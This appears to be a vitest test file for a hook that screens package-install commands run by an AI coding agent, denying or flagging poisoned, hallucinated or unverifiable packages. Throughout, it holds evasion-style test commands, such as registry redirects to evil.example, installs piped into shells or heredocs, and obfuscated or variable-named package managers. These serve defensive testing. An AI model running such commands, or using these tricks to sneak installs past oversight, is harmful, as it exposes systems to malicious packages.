import { describe, expect, it } from "vitest";
import { parseInstallCommand, runClaudeHook } from "../src/hook/claude.js";
import { replayFetchJson } from "../src/intel/http.js";
import type { FetchJson } from "../src/types.js";

describe("parseInstallCommand", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns;

  it.each([
    ["npm i -D a b@1", ["a", "b@1"]],
    ["pnpm add -E @x/y@2", ["@x/y@2"]],
    ["cd app && npm install left-pad", ["left-pad"]],
    ["npm install", []],
    ["npm ci", []],
    ["npx create-foo@latest my-app", ["create-foo@latest"]],
    ["npx -y cowsay hi", ["cowsay"]],
    ["pnpm dlx degit x/y", ["degit"]],
    ["yarn add react; bun add zod", ["react", "zod"]],
    ["bunx tsx a.ts", ["tsx"]],
    ["git status", []],
    ["npm run build && npm test", []],
    ["npm i --save-dev=false foo", ["foo"]],
    ["npm i -SE foo", ["foo"]],
  ])("%s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
    expect(concerns(cmd)).toEqual([]);
  });

  it.each([
    ["sudo npm i evil", ["evil"]],
    ["env FOO=1 npm i evil", ["evil"]],
    ["sh -c 'npm i evil'", ["evil"]],
    ['bash -lc "npm install evil"', ["evil"]],
    ["echo $(npm i evil)", ["evil"]],
    ["x=`npm i evil`", ["evil"]],
    ["npm i a & npm i b", ["a", "b"]],
    ["npm i \\\n  evil", ["evil"]],
    ["if true; then npm i evil; fi", ["evil"]],
    ["(cd app && npm i evil)", ["evil"]],
    ["eval npm i evil", ["evil"]],
    ["cmd /c npm i evil", ["evil"]],
    ["powershell -Command npm i evil", ["evil"]],
    ["& npm i evil", ["evil"]],
    ["C:\\nodejs\\npm.cmd install evil", ["evil"]],
    ["npx.cmd evil-cli", ["evil-cli"]],
    ["/usr/local/bin/npm i evil", ["evil"]],
  ])("sees through wrappers and shell syntax: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it.each([
    ["npm --prefix ./app install evil", ["evil"]],
    ["npm -g i evil", ["evil"]],
    ["npm -w pkg-a i evil", ["evil"]],
    ["npm i -w pkg-a evil", ["evil"]],
    ["pnpm -w add evil", ["evil"]],
    ["pnpm add -w evil", ["evil"]],
    ["pnpm --filter web add evil", ["evil"]],
    ["npm --loglevel silent i evil", ["evil"]],
    ["npm install-test evil", ["evil"]],
    ["npm it evil", ["evil"]],
    ["yarn global add evil", ["evil"]],
    ["yarn workspace web add evil", ["evil"]],
  ])("skips global flags and handles subcommand forms: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it.each([
    ["npm init vite", ["create-vite"]],
    ["npm create vite@latest my-app", ["create-vite@latest"]],
    ["npm init @vue", ["@vue/create"]],
    ["npm init @scope/foo@1", ["@scope/create-foo@1"]],
    ["pnpm create vite", ["create-vite"]],
    ["yarn create next-app", ["create-next-app"]],
    ["bun create vite", ["create-vite"]],
    ["npm init", []],
    ["npm init -y", []],
  ])("maps init/create to the create-* package it runs: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it("npm exec reads -p/--package anywhere before --", () => {
    expect(specs("npm exec cowsay -p evil")).toEqual(["evil"]);
    expect(specs("npm exec --package=evil -- cowsay")).toEqual(["evil"]);
    expect(specs("npm exec --yes -- cowsay -p not-a-package")).toEqual(["cowsay"]);
  });

  it.each([
    "npm i --registry https://evil.example foo",
    "npm i --registry=https://evil.example foo",
    "npm i --@acme:registry=https://evil.example foo",
    "npm_config_registry=https://evil.example npm i foo",
    "NPM_CONFIG_REGISTRY=https://evil.example npm i foo",
    "npm i --userconfig ./x.npmrc foo",
    "npm config set registry https://evil.example && npm i foo",
  ])("flags a registry or config override: %s", (cmd) => {
    expect(concerns(cmd).join(" ")).toMatch(/registry|config/);
  });

  it("does not flag the official registry", () => {
    expect(concerns("npm i --registry=https://registry.npmjs.org/ foo")).toEqual([]);
  });

  it("flags an unrecognised flag and checks its value as a possible package", () => {
    const r = parseInstallCommand("npm i --weird-flag maybe-pkg foo");
    expect(r.specs).toEqual(["maybe-pkg", "foo"]);
    expect(r.concerns.join(" ")).toContain("--weird-flag");
  });

  it("flags installs whose packages come from stdin", () => {
    expect(concerns("cat list.txt | xargs npm i").join(" ")).toContain("stdin");
  });

  it("flags an install command it cannot place, but not plain text in echo or git", () => {
    expect(concerns("time -p npm i evil").length + specs("time -p npm i evil").length).toBeGreaterThan(0);
    expect(concerns("echo npm i evil")).toEqual([]);
    expect(concerns('git commit -m "npm install fix"')).toEqual([]);
    expect(concerns("strace -f npm i evil").join(" ")).toContain("npm");
  });
});

describe("parseInstallCommand fails closed", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");

  it.each(["npm i $(cat pkgs.txt)", 'npm i "$PKG"', "npm i ${PKG}", "npm i `cat pkgs`", "npm i %PKG%", "npm i <(echo x)"])(
    "asks when install arguments use shell expansion: %s",
    (cmd) => expect(concerns(cmd)).toMatch(/expansion/),
  );

  it.each([
    ["npx npm i evil", "evil"],
    ["npx -y pnpm@9 add evil", "evil"],
    ["pnpm exec npm i evil", "evil"],
    ["yarn exec npm i evil", "evil"],
    ["npm exec -- npm i evil", "evil"],
    ["npx -c 'npm i evil'", "evil"],
  ])("follows a package manager run through a runner: %s", (cmd, pkg) => {
    expect(specs(cmd)).toContain(pkg);
  });

  it.each([
    "export npm_config_registry=https://evil.example && npm i foo",
    '$env:npm_config_registry="https://evil.example"; npm i foo',
    '$env:NPM_CONFIG_REGISTRY = "https://evil.example"; npm i foo',
    "setx npm_config_registry https://evil.example",
    "npm set registry https://evil.example",
    "npm c set registry=https://evil.example",
    "echo registry=https://evil.example > .npmrc && npm i foo",
    '[Environment]::SetEnvironmentVariable("npm_config_registry", "https://evil.example")',
  ])("asks on any registry or config redirection: %s", (cmd) => {
    expect(concerns(cmd)).toMatch(/registry|config|\.npmrc/);
  });

  it("asks whenever xargs feeds a package manager, even with visible packages", () => {
    expect(concerns("echo evil | xargs npm i foo")).toMatch(/stdin/);
  });

  it("asks when text is piped into a shell", () => {
    expect(concerns('echo "npm i evil" | sh')).not.toBe("");
    expect(concerns("cat install.txt | bash")).toBe("");
  });

  it("only exempts git subcommands that cannot run commands", () => {
    expect(concerns('git -c alias.x="!npm i evil" x')).not.toBe("");
    expect(concerns('git commit -m "npm install fix"')).toBe("");
  });

  it("asks on unrecognised flag=value tokens and runner --call", () => {
    expect(concerns("npm i --weird=x foo")).toContain("--weird");
    expect(concerns('npx --call="npm i evil"')).toMatch(/call|shell command/);
    expect(specs("npm --package=evil exec cowsay")).toEqual(["evil"]);
  });

  it("re-parses when a wrapper's option value looked like the package manager", () => {
    expect(specs("sudo -u npm pnpm add evil")).toContain("evil");
  });

  it.each([
    ["npm update evil", "evil"],
    ["npm up evil", "evil"],
    ["npm link evil", "evil"],
    ["npm innit vite", "create-vite"],
    ["pnpm up evil", "evil"],
    ["yarn upgrade evil", "evil"],
    ["yarn up evil", "evil"],
    ["bun update evil", "evil"],
    ["bun c vite", "create-vite"],
  ])("covers install-like subcommand aliases: %s", (cmd, pkg) => {
    expect(specs(cmd)).toContain(pkg);
  });

  it("asks on an unknown pnpm/yarn/bun subcommand with arguments, but not on script runs", () => {
    expect(concerns("yarn jest src/x")).toMatch(/subcommand/);
    expect(concerns("pnpm build")).toBe("");
    expect(concerns("npm test")).toBe("");
    expect(concerns("npm uninstall foo")).toBe("");
    expect(concerns("pnpm run build --filter web")).toBe("");
  });
});

describe("parseInstallCommand fails closed, round 2", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");

  it("treats -p before the subcommand as a boolean (npm --parseable)", () => {
    expect(specs("npm -p i evil")).toEqual(["evil"]);
    expect(concerns("npm --package=evil install foo")).toMatch(/package/);
  });

  it("asks on an unknown npm subcommand with arguments", () => {
    expect(concerns("npm frobnicate evil")).toMatch(/subcommand/);
  });

  it.each(["echo npm i evil | sudo sh", "echo npm i evil | /bin/bash -s", "echo npm i evil | env python3", "echo npm i evil | perl"])(
    "asks when text reaches a shell or interpreter through a pipe: %s",
    (cmd) => expect(concerns(cmd)).toMatch(/shell|interpreter/),
  );

  it.each([
    "npm run x -- npm i evil",
    "npm explore lodash -- npm i evil",
    "yarn node -e require('child_process').execSync('npm i evil')",
    "npx some-tool npm i evil",
  ])("asks when a script or tool is handed a package-manager command: %s", (cmd) => {
    expect(concerns(cmd)).not.toBe("");
  });

  it("re-parses yarn workspaces foreach", () => {
    expect(specs("yarn workspaces foreach -A add evil")).toContain("evil");
  });

  it.each(['n"p"m i evil', "n\\pm i evil", "np^m i evil"])("asks on an obfuscated package manager name: %s", (cmd) => {
    expect(concerns(cmd) + specs(cmd).join(" ")).not.toBe("");
  });

  it("removes interior quotes from install arguments", () => {
    expect(specs('npm i e"vi"l')).toEqual(["evil"]);
  });

  it("catches scoped registry config variables", () => {
    expect(concerns("env npm_config_@acme:registry=https://evil.example npm i @acme/x")).toMatch(/registry/);
  });

  it("does not exempt git grep, which can open a pager command", () => {
    expect(concerns("git grep -Onpm i evil")).not.toBe("");
  });
});

describe("runClaudeHook", () => {
  const deps = { fetchJson: replayFetchJson("fixtures"), now: new Date("2026-12-28T12:00:00Z") };
  const input = (command: string, tool = "Bash") =>
    JSON.stringify({ hook_event_name: "PreToolUse", tool_name: tool, tool_input: { command } });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { hookEventName: string; permissionDecision: string; permissionDecisionReason: string } })
      .hookSpecificOutput;

  it("denies a poisoned version and says why", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike"), deps);
    const d = decision(r.stdout);
    expect(d.hookEventName).toBe("PreToolUse");
    expect(d.permissionDecision).toBe("deny");
    expect(d.permissionDecisionReason).toContain("provenance");
    expect(r.exitCode).toBe(0);
  });

  it("denies a hallucinated package name", async () => {
    expect(decision((await runClaudeHook(input("npm i reactt-dom-xyz"), deps)).stdout).permissionDecision).toBe("deny");
  });

  it("stays silent for a clean install so normal permissions still apply", async () => {
    expect((await runClaudeHook(input("npm i safehop-demo-clean"), deps)).stdout).toBe("");
  });

  it("asks the human for sources it cannot verify", async () => {
    expect(decision((await runClaudeHook(input("npm i github:a/b"), deps)).stdout).permissionDecision).toBe("ask");
  });

  it("asks when the registry cannot be reached", async () => {
    const failing: FetchJson = async () => {
      throw new Error("timeout");
    };
    const r = await runClaudeHook(input("npm i left-pad"), { ...deps, fetchJson: failing });
    expect(decision(r.stdout).permissionDecision).toBe("ask");
  });

  it("asks when a requested version does not exist", async () => {
    expect(decision((await runClaudeHook(input("npm i left-pad@99.0.0"), deps)).stdout).permissionDecision).toBe("ask");
  });

  it("guards the PowerShell tool too", async () => {
    const r = await runClaudeHook(input("npm.cmd i safehop-demo-axioslike", "PowerShell"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("asks when a clean install points at another registry", async () => {
    const d = decision((await runClaudeHook(input("npm i safehop-demo-clean --registry https://evil.example"), deps)).stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toContain("registry");
  });

  it("still denies when a concern and a block are both present", async () => {
    const r = await runClaudeHook(input("npm i safehop-demo-axioslike --registry https://evil.example"), deps);
    expect(decision(r.stdout).permissionDecision).toBe("deny");
  });

  it("ignores other tools and non-install commands", async () => {
    expect((await runClaudeHook(JSON.stringify({ tool_name: "Read", tool_input: {} }), deps)).stdout).toBe("");
    expect((await runClaudeHook(input("ls -la"), deps)).stdout).toBe("");
  });

  it("asks on input it cannot parse rather than crashing", async () => {
    expect(decision((await runClaudeHook("not json", deps)).stdout).permissionDecision).toBe("ask");
  });
});

describe("final review fixes: parser", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");

  it.each([
    ["npm install left-pad@1.3.0 > install.log", ["left-pad@1.3.0"]],
    ["npm install left-pad@1.3.0 2>&1 | tail -5", ["left-pad@1.3.0"]],
    ["npm install > /dev/null 2>&1", []],
    ["npm i left-pad >>out.txt 2>/dev/null", ["left-pad"]],
    ["npm i left-pad # add the dep", ["left-pad"]],
    ["npm i left-pad 2>$null", ["left-pad"]],
    ["npm create vite@latest my-app -- --template react", ["create-vite@latest"]],
  ])("ignores redirects, comments and initializer arguments: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it("does not raise a concern for create arguments after --", () => {
    expect(concerns("npm create vite@latest my-app -- --template react")).toBe("");
  });

  it("does not drop a command hidden behind a quoted #", () => {
    expect(specs(`echo "a #" ; npm i evil`)).toEqual(["evil"]);
    expect(specs(`echo 'x # y' && npm i evil`)).toEqual(["evil"]);
  });

  it.each(["PM=pnpm; $PM add evil", "PM=npm && $PM install evil", "pm=npm; ${pm} i evil", "export PM=npm; sudo $PM i evil"])(
    "asks when a variable names the command: %s",
    (cmd) => {
      expect(concerns(cmd)).toMatch(/variable/);
    },
  );

  it("asks when npm pkg set edits dependencies before an install", () => {
    expect(concerns("npm pkg set dependencies.evil=1.0.0 && npm install")).toMatch(/dependencies/);
    expect(concerns("npm pkg set devDependencies.evil=1.0.0")).toMatch(/dependencies/);
    expect(concerns("npm pkg set scripts.test=vitest")).toBe("");
  });

  it.each(["yarn add -C evil", "yarn add -F evil"])("does not treat yarn's boolean -C/-F as taking a value: %s", (cmd) => {
    expect(specs(cmd)).toEqual(["evil"]);
  });

  it("keeps -C and -F as value flags for pnpm and -C for npm", () => {
    expect(specs("pnpm add -C app evil")).toEqual(["evil"]);
    expect(specs("pnpm add -F web evil")).toEqual(["evil"]);
    expect(specs("npm i -C app evil")).toEqual(["evil"]);
  });

  it.each([
    ["npm i a 2>&1 evil", ["a", "evil"]],
    ["npm i a &>log evil", ["a", "evil"]],
  ])("does not split a command at the & of a redirection: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it("still checks the initializer when it comes after --", () => {
    expect(specs("npm create -- evil")).toEqual(["create-evil"]);
    expect(specs("npm init -- @scope/app")).toEqual(["@scope/create-app"]);
  });

  it.each([
    ["npm i >| log evil", ["evil"]],
    ["npm i evil 2>| log", ["evil"]],
  ])("treats >| as a redirection, not a pipe: %s", (cmd, expected) => {
    expect(specs(cmd)).toEqual(expected);
  });

  it("asks when a redirection has no target", () => {
    expect(concerns("npm i evil >")).toMatch(/redirection/);
  });

  it("does not overflow the stack on a huge command", () => {
    expect(() => parseInstallCommand("npm i evil " + "a ".repeat(150000))).not.toThrow();
  });
});

describe("final review fixes: hook always decides", () => {
  const deps = { fetchJson: replayFetchJson("fixtures"), now: new Date("2026-12-28T12:00:00Z") };
  const input = (command: string) => JSON.stringify({ tool_name: "Bash", tool_input: { command } });
  const decision = (stdout: string) =>
    (JSON.parse(stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } }).hookSpecificOutput;

  it("asks instead of hanging when checks pass the deadline", async () => {
    const never: FetchJson = () => new Promise(() => {});
    const r = await runClaudeHook(input("npm i left-pad"), { ...deps, fetchJson: never }, { deadlineMs: 50 });
    const d = decision(r.stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toMatch(/timed out/);
  }, 2000);

  it("asks without checking when a command names too many packages", async () => {
    let calls = 0;
    const counting: FetchJson = async (url) => {
      calls++;
      return deps.fetchJson(url);
    };
    const cmd = "npm i " + Array.from({ length: 60 }, (_, k) => `pkg${k}`).join(" ");
    const d = decision((await runClaudeHook(input(cmd), { ...deps, fetchJson: counting })).stdout);
    expect(d.permissionDecision).toBe("ask");
    expect(d.permissionDecisionReason).toMatch(/too many/);
    expect(calls).toBe(0);
  });

  it("asks on a huge command instead of crashing", async () => {
    const d = decision((await runClaudeHook(input("npm i evil " + "a ".repeat(150000)), deps)).stdout);
    expect(d.permissionDecision).toBe("ask");
  });

  it("asks when checking throws unexpectedly", async () => {
    const broken = { fetchJson: deps.fetchJson, get now(): Date { throw new TypeError("boom"); } };
    const r = await runClaudeHook(input("npm i left-pad"), broken);
    expect(decision(r.stdout).permissionDecision).toBe("ask");
    expect(r.exitCode).toBe(0);
  });
});

describe("final review fixes, round 2: quoting and escapes never hide an install", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");
  const checked = (cmd: string) => specs(cmd).includes("evil") || concerns(cmd) !== "";

  it.each([
    [`npm i ">" evil`],
    [`echo hi \\>& npm i evil`],
    [`echo hi ^>& npm i evil`],
    [`echo "x>"& npm i evil`],
    [`npm i left-pad\\ #x; npm i evil`],
    ["npm i left-pad # note \\\nnpm i evil"],
    ["npm i left-pad <# note #> evil"],
  ])("still sees the install in %s", (cmd) => {
    expect(specs(cmd)).toContain("evil");
  });

  it.each([`bash <<<"npm i evil"`, "bash <<<npm\\ i\\ evil", "sh <<EOF\nnpm i evil\nEOF"])("never stays silent on a here-string or heredoc: %s", (cmd) => {
    expect(checked(cmd)).toBe(true);
  });

  it("asks about a variable command behind wrapper arguments", () => {
    expect(concerns("sudo -u root $PM i evil")).toMatch(/variable/);
  });

  it("flags npm pkg set with flags first, and overrides", () => {
    expect(concerns("npm pkg --json set dependencies.evil=1.0.0")).toMatch(/npm pkg set/);
    expect(concerns("npm pkg set overrides.lodash=npm:evil@1")).toMatch(/npm pkg set/);
  });

  it("asks without parsing a command that is too long", () => {
    expect(concerns("npm i " + "a".repeat(200_000))).toMatch(/too long/);
    expect(concerns("x".repeat(200_000))).toMatch(/too long/);
  });

  it("scans many # characters in linear time", () => {
    const start = Date.now();
    parseInstallCommand("npm i left-pad # " + "npm #".repeat(19_000));
    expect(Date.now() - start).toBeLessThan(1000);
  });
});

describe("final review fixes, round 3", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");
  const checked = (cmd: string) => specs(cmd).includes("evil") || concerns(cmd) !== "";

  it.each([
    [`npm i left-pad &>log evil; echo "hi"`],
    [`bash<<<"npm i evil"`],
    ["${PM/x/npm} i evil"],
    ["n\\\npm i evil"],
    ["np\\\nm i evil"],
    ["npm i left-pad >$(npm i evil)"],
    ["& $env:PM i evil"],
    ["npm pkg --workspace a set dependencies.evil=1.0.0"],
    ["npm i left-pad\u00a0# ; x i evil"],
  ])("never stays silent: %s", (cmd) => {
    expect(checked(cmd)).toBe(true);
  });

  it("asks on any over-long command", () => {
    expect(concerns("x".repeat(200_000))).toMatch(/too long/);
  });

  it("still allows $VAR redirect targets quietly", () => {
    expect(concerns("npm i left-pad 2>$null")).toBe("");
    expect(concerns("$env:CI = 'true'")).toBe("");
  });

  it("joins a bash line continuation without adding a space", () => {
    expect(specs("npm i left-pad \\\n  zod")).toEqual(["left-pad", "zod"]);
  });
});

describe("final review fixes, round 4", () => {
  const specs = (cmd: string) => parseInstallCommand(cmd).specs;
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");
  const checked = (cmd: string) => specs(cmd).includes("evil") || concerns(cmd) !== "";

  it.each([
    // An escaped backslash (`\\`) before a newline is literal; the newline still ends the command.
    ["echo foo\\\\\nnpm i evil"],
    // A trailing backslash does not continue a comment line.
    ["# note \\\nnpm i evil"],
    // PowerShell has no backslash continuation: the second line runs.
    ["Write-Output foo\\\nnpm i evil"],
    // In bash a backtick before a newline opens a command substitution, not a continuation.
    ["echo a`\nnpm i evil`"],
  ])("never lets a line break hide an install: %j", (cmd) => {
    expect(checked(cmd)).toBe(true);
  });

  it.each([
    ["npm i left-pad\uFEFF# ; x i evil"],
    ["npm i left-pad # \rnpm i evil"],
    ["npm i left-pad\u200b evil"],
  ])("asks on invisible or stray control characters: %j", (cmd) => {
    expect(concerns(cmd)).toMatch(/unusual whitespace/);
  });

  it.each([
    [`D="npm i evil #"; $D/x`],
    ["HOME=/tmp/x; $HOME/bin/tool"],
    ["export HOME=/tmp/x && $HOME/bin/tool"],
    ["$X/bin/tool"],
  ])("asks when a variable path could have been set by the command itself: %j", (cmd) => {
    expect(concerns(cmd)).toMatch(/variable|package manager/);
  });

  it("asks when an assignment names a package manager", () => {
    expect(concerns("PM=npm make deps")).toMatch(/assigns/);
    expect(concerns("$env:PM = 'pnpm'")).toMatch(/assigns/);
  });

  it("keeps everyday commands quiet", () => {
    expect(specs("npm i left-pad \\\n  zod")).toEqual(["left-pad", "zod"]);
    expect(concerns("npm i left-pad \\\n  zod")).toBe("");
    expect(concerns("npm test\r\n")).toBe("");
    expect(concerns("NODE_ENV=test npm test")).toBe("");
    expect(concerns(`git commit -m "PM=npm"`)).toBe("");
  });
});

describe("final review fixes, round 5", () => {
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");

  it.each([
    ["npm\u0085i evil"],
    ["npm i left-pad\u0085npm i evil"],
    ["npm i left-pad\u0001 evil"],
    ["npm i left-pad\u009b evil"],
  ])("asks on NEL and other control characters: %j", (cmd) => {
    expect(concerns(cmd)).toMatch(/unusual whitespace/);
  });

  it.each([
    [`export H"OME"=/tmp/x; $HOME/bin/tool`],
    ["export H\\OME=/tmp/x; $HOME/bin/tool"],
    ["printf -v $V /tmp/x; $HOME/bin/tool"],
    [`Set-Variable -Name ("HO"+"ME") -Value x; & $HOME/bin/tool`],
  ])("asks when the command could set a path variable in a disguised way: %j", (cmd) => {
    expect(concerns(cmd)).toMatch(/variable/);
  });

  it.each([[`PM="x npm" make deps`], ["PM=x\\ npm make deps"], [`$env:PM = "x pnpm"`]])(
    "reads the whole quoted or escaped assignment value: %j",
    (cmd) => {
      expect(concerns(cmd)).toMatch(/assigns/);
    },
  );

  it("keeps everyday commands quiet", () => {
    expect(concerns("NODE_ENV=test npm test")).toBe("");
    expect(concerns(`MSG="hello world" node x.js`)).toBe("");
    expect(concerns(`git commit -m "PM=npm"`)).toBe("");
  });
});

describe("final review fixes, round 6", () => {
  const checked = (cmd: string) => {
    const r = parseInstallCommand(cmd);
    return r.specs.includes("evil") || r.concerns.length > 0;
  };

  it.each([
    // bash: `\\` is a literal backslash (the newline ends the line); `\` alone continues it.
    ["echo foo\\\\\nnpm \\\ni evil"],
    // PowerShell: a doubled backtick is a literal backtick; a single one continues the line.
    ["Write-Output foo``\nnpm `\ni evil"],
  ])("reads each line break by the shell's own rule: %j", (cmd) => {
    expect(checked(cmd)).toBe(true);
  });

  it("keeps a plain continuation quiet", () => {
    expect(parseInstallCommand("npm i left-pad \\\n  zod")).toEqual({ specs: ["left-pad", "zod"], concerns: [] });
  });
});

describe("final review fixes, round 7", () => {
  const concerns = (cmd: string) => parseInstallCommand(cmd).concerns.join(" | ");

  it.each([["$HOME/.local/bin/foo --version"], ["cd $HOME && $HOME/bin/tool"], ["mapfile -t HOME < f; $HOME/bin/tool"]])(
    "asks whenever a variable names the program, even a path variable: %j",
    (cmd) => {
      expect(concerns(cmd)).toMatch(/variable/);
    },
  );

  it.each([["n\\pm\u0085i evil"], ["ls\u0001"]])("asks on any control character: %j", (cmd) => {
    expect(concerns(cmd)).toMatch(/unusual whitespace/);
  });

  it.each([[`export "PM=npm"; make deps`], [`export P"M"=npm; make deps`], ["$env:PM = 'C:\\nodejs\\npm.cmd'; node build.js"]])(
    "unquotes assignments the way the shell does: %j",
    (cmd) => {
      expect(concerns(cmd)).toMatch(/assigns/);
    },
  );
});

describe("final review fixes, round 8", () => {
  const checked = (cmd: string) => {
    const r = parseInstallCommand(cmd);
    return r.specs.includes("evil") || r.concerns.length > 0;
  };

  it.each([["echo hi # note \\\nnpm \\\ni evil"], ["echo hi # \\\nnpm i \\\nevil"]])(
    "never lets a comment line's trailing backslash hide an install: %j",
    (cmd) => {
      expect(checked(cmd)).toBe(true);
    },
  );
});
